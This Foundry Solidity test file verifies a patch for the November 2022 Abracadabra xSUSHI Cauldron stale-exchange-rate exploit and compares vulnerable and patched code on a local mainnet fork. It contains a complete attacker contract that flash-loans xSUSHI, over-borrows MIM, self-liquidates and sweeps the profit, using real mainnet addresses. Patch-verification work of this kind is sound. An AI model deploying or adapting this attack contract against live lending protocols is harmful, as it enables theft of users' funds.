// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Abracadabra xSUSHI Cauldron (Nov 2022) stale-rate
// self-liquidation.
//
// The fix (patch/fix.diff): the `solvent` modifier (borrow / removeCollateral) and the
// end-of-cook() solvency check call updateExchangeRate() and judge the position against the
// fresh oracle rate instead of the cached `exchangeRate` slot. The patched runtime in
// patch/runtime/<address>.hex is the patched CauldronMediumRiskV1 master compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The xSUSHI Cauldron at 0xbb02A884… is an EIP-1167 clone that
// delegatecalls the master, so etching the master patches the clone.
//
// Run: _shared/run_poc.sh 2022-11-Kashi_exp --match-path test/Kashi_patch.sol -vv

interface IERC20Lite {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IBentoBoxLite {
    function batchFlashLoan(
        address borrower,
        address[] calldata receivers,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata data
    ) external;
    function setMasterContractApproval(
        address user,
        address masterContract,
        bool approved,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external;
    function deposit(address token_, address from, address to, uint256 amount, uint256 share)
        external
        payable
        returns (uint256 amountOut, uint256 shareOut);
    function withdraw(address token_, address from, address to, uint256 amount, uint256 share)
        external
        returns (uint256 amountOut, uint256 shareOut);
    function balanceOf(address token, address account) external view returns (uint256);
}

interface ICauldronLite {
    function addCollateral(address to, bool skim, uint256 share) external;
    function removeCollateral(address to, uint256 share) external;
    function borrow(address to, uint256 amount) external returns (uint256 part, uint256 share);
    function updateExchangeRate() external returns (bool updated, uint256 rate);
    function liquidate(address[] calldata users, uint256[] calldata maxBorrowParts, address to, address swapper)
        external;
    function exchangeRate() external view returns (uint256);
    function userBorrowPart(address user) external view returns (uint256);
    function userCollateralShare(address user) external view returns (uint256);
    function totalBorrow() external view returns (uint128 elastic, uint128 base);
}

interface ISushiRouterLite {
    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

IBentoBoxLite constant BENTOBOX = IBentoBoxLite(0xF5BCE5077908a1b7370B9ae04AdC565EBd643966);
ICauldronLite constant CAULDRON = ICauldronLite(0xbb02A884621FB8F5BFd263A67F58B65df5b090f3);
address constant MASTER = 0x4a9Cb5D0B755275Fd188f87c0A8DF531B0C7c7D2;
IERC20Lite constant XSUSHI = IERC20Lite(0x8798249c2E607446EfB7Ad49eC89dD1865Ff4272);
IERC20Lite constant MIM = IERC20Lite(0x99D8a9C45b2ecA8864373A26D1459e3Dff1e17F3);
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
ISushiRouterLite constant ROUTER = ISushiRouterLite(0xd9e1cE17f2641f24aE83637ab66a2cca9C378B9F);

/// The attack from test/Kashi_exp.sol (the same calls the Playground's synthetic exploit
/// makes), moved into its own contract so it can run against both versions. The final MIM
/// is swept to `profitReceiver`.
contract KashiAttacker {
    address immutable profitReceiver;

    constructor(address _profitReceiver) {
        profitReceiver = _profitReceiver;
    }

    function run() external {
        MIM.approve(address(ROUTER), type(uint256).max);
        address[] memory receivers = new address[](2);
        receivers[0] = address(this);
        receivers[1] = address(this);
        address[] memory tokens = new address[](2);
        tokens[0] = address(XSUSHI);
        tokens[1] = address(MIM);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 450_000 * 1e18;
        amounts[1] = 0;
        BENTOBOX.batchFlashLoan(address(this), receivers, tokens, amounts, new bytes(1));
        MIM.transfer(profitReceiver, MIM.balanceOf(address(this)));
    }

    function onBatchFlashLoan(address, address[] calldata, uint256[] calldata, uint256[] calldata, bytes calldata)
        external
    {
        BENTOBOX.setMasterContractApproval(address(this), MASTER, true, uint8(0), bytes32(0), bytes32(0));
        XSUSHI.approve(address(BENTOBOX), type(uint256).max);
        BENTOBOX.deposit(address(XSUSHI), address(this), address(this), 0, 420_000 * 1e18);
        CAULDRON.addCollateral(address(this), false, 420_000 * 1e18);
        CAULDRON.borrow(address(this), 800_000 * 1e18);
        CAULDRON.updateExchangeRate();
        address[] memory users = new address[](1);
        users[0] = address(this);
        uint256[] memory maxBorrowParts = new uint256[](1);
        maxBorrowParts[0] = 680_000 * 1e18;
        CAULDRON.liquidate(users, maxBorrowParts, address(this), address(0));
        BENTOBOX.withdraw(
            address(XSUSHI), address(this), address(this), 0, BENTOBOX.balanceOf(address(XSUSHI), address(this))
        );
        BENTOBOX.withdraw(address(MIM), address(this), address(this), 0, BENTOBOX.balanceOf(address(MIM), address(this)));
        uint256 swapAmount = 450_000 * 1e18 * 10_005 / 10_000 - XSUSHI.balanceOf(address(this));
        address[] memory path = new address[](3);
        path[0] = address(MIM);
        path[1] = WETH;
        path[2] = address(XSUSHI);
        ROUTER.swapTokensForExactTokens(swapAmount, type(uint256).max, path, address(this), block.timestamp);
        XSUSHI.transfer(address(BENTOBOX), 450_225 * 1e18);
    }
}

contract KashiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4a9cb5d0b755275fd188f87c0a8df531b0c7c7d2.hex";

    address profit = makeAddr("profit");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_928_289);
        vm.label(address(CAULDRON), "Cauldron (xSUSHI clone)");
        vm.label(MASTER, "CauldronMaster");
        vm.label(address(BENTOBOX), "BentoBoxV1");
    }

    function _applyPatch() internal {
        vm.etch(MASTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (KashiAttacker) {
        return new KashiAttacker{salt: bytes32(uint256(0x4a51))}(profit);
    }

    function _cauldronMim() internal view returns (uint256) {
        return BENTOBOX.balanceOf(address(MIM), address(CAULDRON));
    }

    /// Control: on the original code the self-liquidation nets ~99,017 MIM.
    function test_vulnerable_selfLiquidationProfit() public {
        uint256 mimBefore = _cauldronMim();
        KashiAttacker attacker = _newAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker MIM profit", MIM.balanceOf(profit), 18);
        emit log_named_decimal_uint("vulnerable: Cauldron MIM (BentoBox shares) lost", mimBefore - _cauldronMim(), 18);
        emit log_named_decimal_uint(
            "vulnerable: debt-part left on the attacker", CAULDRON.userBorrowPart(address(attacker)), 18
        );
        assertGt(MIM.balanceOf(profit), 99_000e18, "vulnerable Cauldron should be drained");
    }

    /// The patched Cauldron: the same attack reverts at the 800,000 MIM borrow.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 mimBefore = _cauldronMim();
        (uint128 elasticBefore, uint128 baseBefore) = CAULDRON.totalBorrow();
        emit log_named_decimal_uint("patched: cached exchangeRate before the attack", CAULDRON.exchangeRate(), 18);

        KashiAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        attacker.run();

        (uint128 elasticAfter, uint128 baseAfter) = CAULDRON.totalBorrow();
        emit log_named_decimal_uint("patched: attacker MIM", MIM.balanceOf(profit), 18);
        emit log_named_decimal_uint("patched: Cauldron MIM (BentoBox shares) before", mimBefore, 18);
        emit log_named_decimal_uint("patched: Cauldron MIM (BentoBox shares) after", _cauldronMim(), 18);
        assertEq(MIM.balanceOf(profit), 0, "attacker gets no MIM");
        assertEq(MIM.balanceOf(address(attacker)), 0, "attacker contract holds no MIM");
        assertEq(_cauldronMim(), mimBefore, "Cauldron keeps all its MIM");
        assertEq(elasticAfter, elasticBefore, "no new debt");
        assertEq(baseAfter, baseBefore, "no new debt parts");
        assertEq(CAULDRON.userBorrowPart(address(attacker)), 0, "no position opened");
    }

    /// The patch keeps borrowing working: an honest borrower can borrow up to the limit
    /// under the FRESH rate, can remove spare collateral, and cannot over-borrow.
    function test_patched_borrowUsesFreshRate() public {
        _applyPatch();
        uint256 staleRate = CAULDRON.exchangeRate();
        address alice = makeAddr("alice");
        deal(address(XSUSHI), alice, 420_000e18);

        vm.startPrank(alice);
        BENTOBOX.setMasterContractApproval(alice, MASTER, true, 0, bytes32(0), bytes32(0));
        XSUSHI.approve(address(BENTOBOX), type(uint256).max);
        (, uint256 shares) = BENTOBOX.deposit(address(XSUSHI), alice, alice, 420_000e18, 0);
        CAULDRON.addCollateral(alice, false, shares);

        // 500,000 MIM against 420,000 xSUSHI is solvent under the fresh ~0.5335 rate.
        CAULDRON.borrow(alice, 500_000e18);
        uint256 freshRate = CAULDRON.exchangeRate();
        emit log_named_decimal_uint("patched: exchangeRate after borrow", freshRate, 18);
        assertGt(freshRate, staleRate, "borrow refreshed the oracle rate");
        assertGt(BENTOBOX.balanceOf(address(MIM), alice), 0, "alice received MIM");
        assertGt(CAULDRON.userBorrowPart(alice), 0, "debt recorded");

        // Spare collateral can still be removed while staying solvent.
        CAULDRON.removeCollateral(alice, 10_000e18);
        assertEq(CAULDRON.userCollateralShare(alice), shares - 10_000e18);

        // Another 300,000 MIM (800,000 total, the attack's size) is insolvent at the fresh rate.
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        CAULDRON.borrow(alice, 300_000e18);
        vm.stopPrank();
    }
}
